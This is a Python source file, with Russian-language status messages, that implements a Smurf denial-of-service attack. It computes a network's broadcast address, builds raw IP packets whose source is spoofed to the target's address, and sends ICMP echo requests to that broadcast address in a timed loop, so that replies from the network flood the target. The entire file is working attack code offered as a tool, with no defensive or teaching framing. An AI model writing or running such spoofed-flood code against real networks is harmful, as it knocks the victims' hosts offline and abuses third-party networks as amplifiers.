import socket
import struct
import time

import ipaddress
from rich.console import Console
from rich.progress import track
from rich.panel import Panel

from values import DEFAULT_SMURF_PACKET_COUNT, DEFAULT_SMURF_PACKET_INTERVAL, ICMP_ECHO_REQUEST
from utils import calculate_checksum

console = Console()


def get_default_mask(ip_str):
    first_octet = int(ip_str.split('.')[0])
    if 0 <= first_octet <= 127:
        # Class A
        return '255.0.0.0'
    elif 128 <= first_octet <= 191:
        # Class B
        return '255.255.0.0'
    elif 192 <= first_octet <= 223:
        # Class C
        return '255.255.255.0'
    else:
        # Для классов D и E или некорректных адресов
        return None

def calculate_broadcast(ip_str, mask_str):
    ip = int(ipaddress.IPv4Address(ip_str))
    mask = int(ipaddress.IPv4Address(mask_str))
    broadcast = ip | (~mask & 0xFFFFFFFF)
    return str(ipaddress.IPv4Address(broadcast))

def get_broadcast_address(ip_str):
    mask = get_default_mask(ip_str)
    if not mask:
        return None
    broadcast = calculate_broadcast(ip_str, mask)
    return broadcast

def build_ip_header(source_ip, dest_ip, payload_len):
    version = 4
    ihl = 5
    ver_ihl = (version << 4) + ihl
    tos = 0
    total_length = 20 + payload_len
    identification = 54321
    flags_offset = 0
    ttl = 64
    protocol = socket.IPPROTO_ICMP
    checksum_ip = 0
    src = socket.inet_aton(source_ip)
    dst = socket.inet_aton(dest_ip)

    ip_header = struct.pack('!BBHHHBBH4s4s',
        ver_ihl, tos, total_length, identification, flags_offset,
        ttl, protocol, checksum_ip, src, dst)

    checksum_ip = calculate_checksum(ip_header)
    ip_header = struct.pack('!BBHHHBBH4s4s',
        ver_ihl, tos, total_length, identification, flags_offset,
        ttl, protocol, socket.htons(checksum_ip), src, dst)

    return ip_header

def build_icmp_echo(seq):
    icmp_type = ICMP_ECHO_REQUEST  
    code = 0
    checksum_icmp = 0
    identifier = 1234
    sequence = seq
    payload = b'Q' * 56  

    icmp_header = struct.pack('!BBHHH', icmp_type, code, checksum_icmp, identifier, sequence)
    checksum_icmp = calculate_checksum(icmp_header + payload)
    icmp_header = struct.pack('!BBHHH', icmp_type, code, socket.htons(checksum_icmp), identifier, sequence)

    return icmp_header + payload

def smurf_attack(target_ip, broadcast_ip, count=DEFAULT_SMURF_PACKET_COUNT, interval=DEFAULT_SMURF_PACKET_INTERVAL):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    except PermissionError:
        console.print("[red]Ошибка:[/] нужно запустить с правами администратора/root.")
        return

    console.print(Panel(f"Запуск Smurf атаки на [cyan]{target_ip}[/cyan] через broadcast [magenta]{broadcast_ip}[/magenta]", border_style="blue"))

    for i in range(1, count + 1):
        icmp_packet = build_icmp_echo(i)
        ip_header = build_ip_header(target_ip, broadcast_ip, len(icmp_packet))
        packet = ip_header + icmp_packet

        s.sendto(packet, (broadcast_ip, 0))
        console.print(f"[yellow]Пакет {i}[/yellow] отправлен: поддельный src=[cyan]{target_ip}[/cyan] -> dst=[magenta]{broadcast_ip}[/magenta]")

        time.sleep(interval)

    console.print(Panel("[green]Smurf атака завершена[/green]", border_style="green"))